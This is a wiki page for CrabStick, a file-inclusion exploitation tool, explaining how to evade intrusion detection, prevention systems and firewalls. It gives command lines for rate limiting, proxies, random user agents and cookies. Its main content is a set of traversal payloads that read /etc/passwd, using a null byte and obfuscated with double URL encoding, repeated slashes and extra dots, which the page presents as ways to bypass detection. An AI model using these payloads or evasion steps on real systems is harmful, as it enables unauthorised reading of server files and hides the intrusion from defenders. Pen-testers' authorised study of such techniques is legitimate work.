# Filter evasion techniques
During a pen-test a successful payload can be intercepted by many things and dropped/modified to because a dysfunctional payload. It best during a pen-test that you do not get detected while doing this. The devices that you want to avoid are.
* IDS (Intrusion detection systems)
* Firewalls 
* IPS (Intrusion prevention systems)

There are many things that CrabStick's will do to avoid detection. 
## Rate limiting
The first option available to you is rate limiting. If a huge amount of packets are being blasted (emulating a DOS attack) to a server from the same IP address this will likely be picked up by a an IDS/IPS. To stop this slow down, and smell the roses. 
```
$ python crabstick.py --url="www.example.com/vuln.php?temp=puppy.png" --rate-limit="20s"
```

The above will limit 20 requests per second. Below is the syntax 
```
--rate-limit=<n>s/m/h/d 
```
## Proxies 
Another way would be to add a proxy. If the proxy is in a white-list of IP's then this could allow for relaxed rules being enforced. Ohh and it does add a bit off anonymity
```
$ python crabstick.py --url="www.example.com/vuln.php?temp=puppy.png" --proxy="10.10.15.168:8080" 
```

## User agents 
User agents are a browsers way of letting the web-server know that the request was made with a certain browser. By default, CrabStick uses a user agent of;
```
"CrabStick-2.0.1 (https://github.com/Hack-Hut/CrabStick)"
```
This is similar to SQLmap. 

If you do want to be sneaky, I would recommend that you specify a different user-
### Custom user-agent 
 
```
$ python crabstick.py --url="www.example.com/vuln.php?temp=puppy.png" --agent=Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko)" 
```
The main reason for this feature is, if the web-server only accepts requests that contain a special user-agent. 

### Random user-agent 
Okay I know what you're thinking, "that seems like a lot of effort". So I added another option, this options will just pick a random user agent (from a dictionary) every request.  This requires much less effort and I would recommend using this option of pretty much every occasion. 

```
$ python crabstick.py --url="www.example.com/vuln.php?temp=puppy.png" --random-agent" 
```

## Cookies 
Yes, yes. I know that cookies don't really have much to do with filter evasion, but I didn't want to give cookies an entire wiki page. You can specify the cookies that are in every request by using the cookie option like so.  

```
$ python crabstick.py --url="www.example.com/vuln.php?temp=puppy.png" --cookies="user_id=0; _tme=9000l.09; tz=jim" 
```
```
--cookies="<name 1>=<value 1>; <name n>=<value n>"
```

## URL-encoding 
Crabsticks can encode payloads in different ways 
### No-encoding
URL is sent with no encoding.
### Single-encoding
URL is encoded using a URL encoder.
### Double-URL-encoding 
URL is double encoded using a URL encoder. This can be used to bypass many filters. 

Crabsticks does all of this by default. 
``` 
$ python3 crabstick.py --url="www.example.com/vuln.php?temp=puppy.png"
```
This command will generate many, payloads and one will look like this 
```
www.example.com/vuln.php?temp=../../../etc/passwd%00 -------> 
www.example.com%252Fvuln.php%253Ftemp%253D..%252F..%252F..%252Fetc%252Fpasswd%252500
```
This is the payload double URL encoded with a null byte injection. 

You can try this your self here;

https://meyerweb.com/eric/tools/dencoder/

## Slashes 
### Double Slash
Double slash will replace one slash with two. This again can defeat default some regular expressions used to detect Local/Remote file inclusions. 
```
www.example.com/vuln.php?temp=../../../etc/passwd%00 -------> 
www.example.com/vuln.php?temp=..//..//..//etc//passwd%00
```
### Mega Slash 
Mega slash is a used to one up the double slash. This replaces, one slash with 10 slashes. Some IDS's, AV's etc can detect double slashes but will not notice the mega slash technique. 
```
www.example.com/vuln.php?temp=../../../etc/passwd%00 -------> 
www.example.com/vuln.php?temp=..//////////..///////////..///////////etc///////////passwd%00
```
To do any of these techniques just do the following
```
$ python3 crabstick.py --url="www.example.com/vuln.php?temp=puppy.png"
```
Crabsticks doese all this by default. 

## Dot's 
The number of dot's can be changes as well as the number of slashes ("read above") to evade filters. Consider the following example. 

```
www.example.com/vuln.php?temp=../../../etc/passwd%00 -------> 
www.example.com/vuln.php?temp=..../..../..../etc/passwd%00
```

Again Crabstick does all of this by default. 
```
$ python3 crabstick.py --url="www.example.com/vuln.php?temp=puppy.png"
```


***

In the end a Crabstick pay load can look very strange. 
```
www.example.com/vuln.php?temp=../../../etc/passwd
```
-------> 
```
www.example.com/vuln.php?temp=..........%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F..........%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F..........%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2Fetc%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2Fpasswd%2500
```